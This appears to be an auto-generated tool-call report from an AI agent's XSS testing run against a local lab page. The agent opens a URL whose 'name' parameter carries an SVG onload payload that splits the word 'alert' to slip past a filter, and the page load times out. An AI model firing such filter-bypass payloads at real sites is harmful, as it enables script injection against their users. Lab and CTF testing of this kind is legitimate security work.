# Tool Call Report: use_browser

## Basic Info

- **Tool**: use_browser
- **Task**: 1-3-1
- **Identifier**: test_alert_concat_bypass
- **Call ID**: 3KtIIz5OoJB7NAcuRlyJbDGdlRX

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
headless: "yes"
op: open
session: ai-browser
timeout: 15
url: http://127.0.0.1:32863/page?name=%3Csvg%20onload%3Dwindow%5B%27al%27%2B%27ert%27%5D(%27XSS%27)%3E
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] browser opened, session=ai-browser, headless=true
[error] failed to navigate to http://127.0.0.1:32863/page?name=%3Csvg%20onload%3Dwindow%5B%27al%27%2B%27ert%27%5D(%27XSS%27)%3E: wait page load: context deadline exceeded
``````````

## STDERR

(empty)
